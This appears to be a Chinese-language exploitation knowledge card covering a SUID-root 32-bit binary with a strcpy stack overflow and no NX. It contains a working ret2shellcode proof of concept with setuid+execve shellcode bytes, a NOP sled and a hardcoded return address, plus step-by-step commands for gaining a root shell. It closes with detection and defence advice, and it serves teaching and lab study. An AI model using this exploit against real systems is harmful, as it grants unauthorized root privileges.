---
id: binary-pwn-stack-suid-strcpy-ret2shellcode-nop-sled-root
title: SUID 二进制 strcpy 栈溢出 ret2shellcode：无 NX 下 NOP 滑板 + 硬编码栈地址，普通用户直接获得 root shell
type: scenario
domain: binary
path: binary/pwn/stack
technique: suid-strcpy-ret2shellcode-nop-sled
aliases:
- SUID 栈溢提权
- ret2shellcode SUID
- NOP 滑板
- EIP 覆盖 412 偏移
- 硬编码栈地址
- 无 NX 栈执行
tags:
- pwn
- stack-overflow
- ret2shellcode
- suid
- privilege-escalation
- nop-sled
- no-nx
- 32bit
- linux
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V744
  verified_at: '2026-11-14T09:25:28+08:00'
  notes: 已对照原文与全部28图核对：SUID vuln.c(char data[400];strcpy(data,argv[1]))、cyclic 崩溃 EIP=0x65616164→chr 得 'daae'→offset 412（图08/09）、412-53=359 NOP（图12）、53 字节 setuid+execve shellcode（图11，逐字节与原文一致）、p32(0xffffcd90) 硬编码栈地址、./vuln $(python2 shell.py) 实机拿到 root whoami（图13）均与原文一致。硬编码栈地址依赖 ASLR 关闭，卡片已注明该限制并给出现代环境变体。原文未标注组件版本，未设 affected_versions。dedup 全 related 无 duplicate；dup-scan.json 无涉及本卡 pair。
---

## 一句话结论

对一个设置了 SUID root、没有 NX、用 strcpy 把 argv[1] 复制进 400 字节栈缓冲区的 32 位程序，普通本地用户用 cyclic 量出到 EIP 的偏移 412，构造 359 字节 NOP 滑板 + 53 字节 setuid(0)+execve("/bin/sh") shellcode + 覆盖 EIP 为缓冲区附近的栈地址，程序返回时即在 root 有效 UID 下执行 shellcode，直接拿到 root shell。

## 原理

- **SUID 提权面**：二进制设置 SUID 位（Set owner User Id）后，任意用户执行它时进程的有效 UID 变为文件属主（通常是 root）。如果攻击者能劫持该程序的控制流执行任意代码，代码就继承 root 有效 UID，等价于本地提权。
- **溢出点**：`char data[400]; strcpy(data, argv[1]);` 不检查长度，argv[1] 可远长于 400 字节，依次覆写保存的 EBP 和返回地址 EIP。strcpy、strcat、strcmp 这类函数家族都是同类危险 API。
- **无 NX 才能 ret2shellcode**：栈内存页可执行时，溢出数据里的字节可以直接当指令执行；把 shellcode 放在栈上并让 EIP 跳过去即可。NX 打开后这条路被封死，只能转向 ROP（复用可执行段里的代码片段）。
- **NOP 滑板**：栈地址受 argv 长度、环境变量和 ASLR 影响，精确命中 shellcode 起始地址很难；用大量 0x90（NOP）填充，EIP 只要落进滑板范围就会一路滑到 shellcode，提高成功率。
- **偏移与布局**：用 `cyclic(500)` 崩溃后读 EIP，`cyclic_find('daae')` 得到 412，即缓冲区到 EIP 的填充长度；shellcode 53 字节，故 NOP 滑板取 412-53=359 字节；最后 4 字节覆盖 EIP 为栈地址（原文环境 0xffffcd90）。
- **限制**：原文环境栈地址固定（ASLR 未生效或环境稳定），硬编码 0xffffcd90 才可复现；现代系统默认开启 ASLR 时需要配合栈地址泄露、ret2reg/jmp esp 或大范围滑板爆破，否则该地址会漂移。

## 触发条件

- 本地存在 SUID root 的二进制，且其栈可执行（编译时未启用 NX / `-z execstack`）。
- 程序中存在 strcpy/strcat 等无边界复制，且长度与内容可控（如取自 argv）。
- 栈地址可预测：ASLR 关闭，或靶机环境固定使硬编码地址稳定。
- 普通用户对该二进制有执行权限（SUID 程序的常见场景）。

## 利用步骤

1. 枚举 SUID 文件：`find / -perm -u=s -type f 2> /dev/null`，在结果中发现自定义的 SUID 二进制（如 vuln）。
2. 确认无保护：checksec 查看 NX 关闭、无 canary、无 PIE；确认栈可执行。
3. 确定偏移：`payload = cyclic(500)` 送入程序触发 SIGSEGV，读崩溃时 EIP 的 4 字节（如 `daae`），`cyclic_find('daae')` 得 412。
4. 选 shellcode：使用带 setuid(0) 的 53 字节 x86 execve("/bin/sh") shellcode，确保即使有效 UID 未完全传递也能主动提权。
5. 组 payload：`b'\x90'*359 + shellcode + p32(stack_addr)`，stack_addr 指向缓冲区内的滑板区域。
6. 执行 `./vuln "$(python2 shell.py)"`，在获取的 shell 中 `whoami` 应为 root。

## PoC

```python
from pwn import *

# 53 字节：setuid(0) + execve("/bin/sh")
shellcode = (
    b"\x31\xc0\x31\xdb\xb0\x17\xcd\x80"
    b"\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c"
    b"\xb0\x0b\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80"
    b"\x31\xdb\x89\xd8\x40\xcd\x80"
    b"\xe8\xdc\xff\xff\xff/bin/sh"
)
stack_addr = 0xffffcd90  # 原文环境固定栈地址；ASLR 开启时不可直接复用

payload  = b"\x90" * (412 - len(shellcode))
payload += shellcode
payload += p32(stack_addr)
print(payload)
```

```bash
# 偏移测量
python2 -c "from pwn import *; print(cyclic(500))" | ./vuln
# 崩溃后 EIP 含 daae -> cyclic_find('daae') = 412
```

## 变体与关联

- 变体：NX 开启时改用 ROP，复用程序内 system@plt 与参数字符串（见 [[binary-pwn-rop-split-pop-rdi-ret-system-cat-flag]]）。
- 变体：ASLR 开启时先泄露栈地址，或用 `jmp esp`/call eax 等间接跳转配合 NOP 滑板（见 [[binary-pwn-stack-ret2reg-call-eax-stack-shellcode]]）。
- 关联卡片：[[binary-pwn-stack-arbitrary-null-byte-return-redirect-shellcode]]（另一种把返回地址改到栈上滑板的方式）。

## 检测与防御

- 检测：SUID 程序频繁崩溃并产生 core dump；进程以 root 有效 UID 启动 shell；审计系统中新增或异常的 SUID 文件。
- 防御：编译时启用 NX（默认 `-z noexecstack`）、stack canary、PIE/FORTIFY；用有边界检查的函数替换 strcpy/strcat；尽量移除不必要的 SUID 位或改用能力/服务降权；确保 `kernel.randomize_va_space=2`（ASLR 开启）。
